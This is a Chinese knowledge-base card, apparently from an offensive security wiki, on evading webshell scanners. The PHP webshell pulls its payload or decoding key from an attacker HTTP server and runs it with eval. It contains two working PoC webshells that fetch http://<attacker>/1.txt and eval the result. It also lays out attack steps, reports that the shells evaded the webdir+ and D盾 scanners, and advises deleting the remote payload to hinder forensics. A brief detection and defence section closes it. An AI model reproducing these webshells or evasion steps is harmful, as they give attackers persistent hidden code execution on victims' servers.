---
id: web-php-rce-webshell-remote-http-payload-sandbox-evasion
title: PHP WebShell 免杀：运行时从远程 HTTP 获取 payload 或解码参数，绕过沙盒/动态查杀
type: scenario
domain: web
path: web/php/rce
technique: webshell-remote-http-payload-sandbox-evasion
tags:
- php
- webshell
- evasion
- sandbox
- remote-payload
- http
- allow-url-fopen
cve: []
severity: medium
confidence: high
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V934
  verified_at: '2026-11-17T23:09:10+08:00'
  notes: 已对照原文及图核对：远程取参/取 payload 两段 PoC 与原文一致（fopen http:// + fgets 循环 + eval）；webdir+ 0/1（图06/08）、D盾 4 文件 0 可疑（图09）、蚁剑密码 zero 默认编码器连接成功（图07）均属实。与既有 environment-differential/copy 远程马等卡仅 related，非同链；dup-scan 无相关 pair。原文未给 PHP 版本与 D盾 版本，卡片未虚构。非组件类，未设 versions。
url: /docs/web/php/rce/web-php-rce-webshell-remote-http-payload-sandbox-evasion/
draft: false
kb_aliases:
- 远程 payload webshell
- HTTP 取参免杀
- 远程加载 webshell
- 沙盒查杀绕过
- fopen http eval
---

## 一句话结论

把 webshell 的恶意代码（或凯撒移位的位移值等解密参数）放到攻击者控制的 HTTP 服务器上，落地文件只保留 `fopen("http://...")` 读取与 `eval`：静态扫描看不到 payload 字面量，沙盒/动态查杀在自己的环境执行时要么取不到远程内容、要么只看到无害的读取动作，真实请求到达时才从攻击者服务器取得代码并执行；原文用该方式生成的马通过 webdir+ 0/1 与 D盾 0 可疑，并能被蚁剑以默认编码器连接执行。

## 原理

- **检测差异来自“值不在文件里”**：静态查杀只能匹配文件内容；沙盒查杀会把文件跑一遍看行为，但沙盒通常没有攻击者的外部 HTTP 内容（网络受限、目标地址不同、或只在检测时返回无害内容），因此运行结果与真实环境不同。
- **两级用法**：① 只远程取“参数”——例如凯撒密码的位移值 `$x`，本地仍保留密文与解码逻辑，沙盒跑出的 `$x` 不受控（原文观察到本地写死/运行的参数会被百度杀毒跑出来），改为 HTTP 取数后本地不再有可判定的恶意值；② 直接远程取 payload——本地只有 `fopen` + `eval`，恶意代码完全在远端文件里。
- **为什么能执行**：PHP 的 `fopen` 支持 `http://` 包装器（`allow_url_fopen=On` 时），读出远端文本赋给变量后 `eval` 即执行；不需要 `allow_url_include`，因为不是 `include` 远端文件，而是读内容后求值。
- **检测盲区**：文件里的可疑点只剩“请求外部 HTTP + eval 动态结果”，若扫描器规则只盯明文 sink 组合，会判 0 检出；原文 D盾 对 4 个样本均 0 可疑。真实危害依赖目标/沙盒的出网能力与攻击者服务器的可用性。

## 触发条件

- 目标 PHP 开启 `allow_url_fopen`（默认开启），`eval` 未被禁用。
- webshell 文件可落地并可被访问；攻击者有一台可被目标访问的 HTTP 服务器（可用 VPS/公网对象存储）。
- 查杀工具为静态正则或网络受限的沙盒；若沙盒能访问攻击者服务器并跟随执行，该手法失效。
- 真实请求时攻击者服务器返回待执行 PHP 代码；远程内容需要与本地解码逻辑匹配（明文或编码后）。

## 利用步骤

1. 在攻击者服务器放置 `1.txt`，内容为待执行 PHP（如 `system($_POST['cmd']);`），或放置解码参数（如移位值 `3`）。
2. 落地 webshell：用 `fopen($url,'r')` 循环 `fgets` 读取内容，赋给属性后 `@eval(...)`；可保留注释包裹与类封装降低静态特征。
3. 用目标扫描器复测（原文 webdir+ 与 D盾），确认本地文件 0 检出。
4. 用蚁剑等客户端连接（原文密码参数 `zero`、默认编码器连接成功），或手工 POST 命令验证执行。
5. 攻击结束后可删除远端 payload 使落地文件失效，降低取证价值；注意目标出网日志与代理。

## PoC

远程取 payload（原文简化版）：

```php
<?php
class KUYE{
    public $a = 'yshasaui'; public $b = '';
    function __construct(){
        $url = "http://<attacker>/1.txt";
        $fp = fopen($url, 'r');
        stream_get_meta_data($fp);
        while (!feof($fp)) { $body .= fgets($fp, 1024); }
        $this->b = $body;
        @eval("/*GnSpe=121u*/".$this->b."/*Gn212Spe=u*/");
    }}
new KUYE();
```

远程取解码参数（凯撒位移 `$x` 从远端读取，本地只存密文）：

```php
<?php
class FKPC{
    function __construct(){
        $url = "http://<attacker>/1.txt";
        $fp = fopen($url, 'r'); stream_get_meta_data($fp);
        while (!feof($fp)) { $body .= fgets($fp, 1024); }
        $this->x = $body;
        $this->TQYV = "bs^i%!\MLPQXwbolZ&8";
        $this->WZDM = @HHGJ($this->TQYV, $this->x);
        @eval("/*#jkskjwjqo*/".$this->WZDM."/*sj#ahajsj*/");
    }}
new FKPC();
function HHGJ($UyGv, $x){
    $svfe = array();
    for ($i=0; $i<strlen($UyGv); $i++) { $svfe[] = chr(ord($UyGv[$i]) + $x); }
    return implode($svfe);
}
```

原文实测：webdir+ 对远程取参与直接取 payload 样本均 0/1 通过，D盾 对 4 个样本 0 可疑；蚁剑连接远程取 payload 的马返回「连接成功」。未给出目标 PHP 版本。

## 变体与关联

- 变体：远端改为 `data://`、DNS TXT、云笔记/对象存储、WebDAV；也可用 HTTPS 或带鉴权的 URL 规避沙盒探测。
- 变体：远端只提供解码密钥/移位值，本地代码与密文不变，适合复用已有编码马。
- 关联：`[[web-php-rce-webshell-environment-differential-evasion]]`（用 $_SERVER 排序、QUERY_STRING、$GLOBALS 等环境值让检测环境与运行环境求值不同的同族思路）、`[[web-php-rce-bt-waf-copy-remote-godzilla-encoded-shell]]`（服务端 copy 远程拉取马）、`[[web-php-file-inclusion-rfi-http-include-rce]]`（include 远程文件的 RFI 变体）。
- 边界：`allow_url_fopen=Off`、出网被完全阻断、沙盒可回连攻击者服务器并执行时失效；远程服务器不可用会导致马无法执行（原文脚本用 try/异常跳过的思路同样适用）。

## 检测与防御

- 检测：监控 Web 进程发起的出站 HTTP 请求（尤其读到内容后紧跟 eval/动态调用）；在沙盒/动态检测中提供可控外网或 DNS sinkhole，观察回连。
- 静态：把 `fopen(http://...)`/`file_get_contents(http://...)` 后接 eval/变量函数调用列为可疑链，而不仅是明文 payload 关键字。
- 防御：Web 服务器禁止不必要的出网；`allow_url_fopen=Off`；`disable_functions` 禁用 eval；上传目录禁解析；RASP 监控远程读取 + 动态执行组合。
